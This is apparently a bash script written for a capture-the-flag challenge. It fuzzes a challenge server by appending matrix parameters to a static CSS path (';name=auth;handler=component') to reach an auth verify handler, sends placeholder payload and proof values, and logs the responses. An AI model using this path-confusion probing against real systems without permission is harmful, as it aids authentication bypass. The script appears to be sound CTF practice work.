#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34199}"
out_dir="$(cd "$(dirname "$0")" && pwd)/component_query_invoke"
mkdir -p "$out_dir"

payloads=(
  "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
  "NHNC{AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA}"
)
proofs=(
  "BBBBBBBBBBBBBBBB"
  "57fe2f67db2f49ae843935177832bd6b"
)

i=0
{
  printf 'base=%s\n' "$base"
  for payload in "${payloads[@]}"; do
    for proof in "${proofs[@]}"; do
      ep="$(python3 -c 'import sys,urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$payload")"
      ef="$(python3 -c 'import sys,urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$proof")"
      for path in \
        "/assets/manual.css;name=auth;handler=component?payload=$ep&proof=$ef" \
        "/assets/manual.css;name=auth;handler=component?invoke=verify&payload=$ep&proof=$ef" \
        "/assets/manual.css;name=auth;handler=component?call=verify&payload=$ep&proof=$ef" \
        "/assets/manual.css;name=auth;handler=component?method=verify&payload=$ep&proof=$ef"; do
        i=$((i + 1))
        body="$out_dir/$(printf '%02d' "$i").body"
        headers="$out_dir/$(printf '%02d' "$i").headers"
        : > "$body"; : > "$headers"
        code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$path" || true)"
        printf '\n%s code=%s bytes=%s\n' "$path" "$code" "$(wc -c < "$body" | tr -d ' ')"
        awk 'BEGIN{IGNORECASE=1}/^(HTTP|Content-Type|Content-Length|Location|Set-Cookie)/{print}' "$headers"
        LC_ALL=C tr '\n' ' ' < "$body" | head -c 1000
        printf '\n'
      done
    done
  done
} | tee "$out_dir/summary.txt"
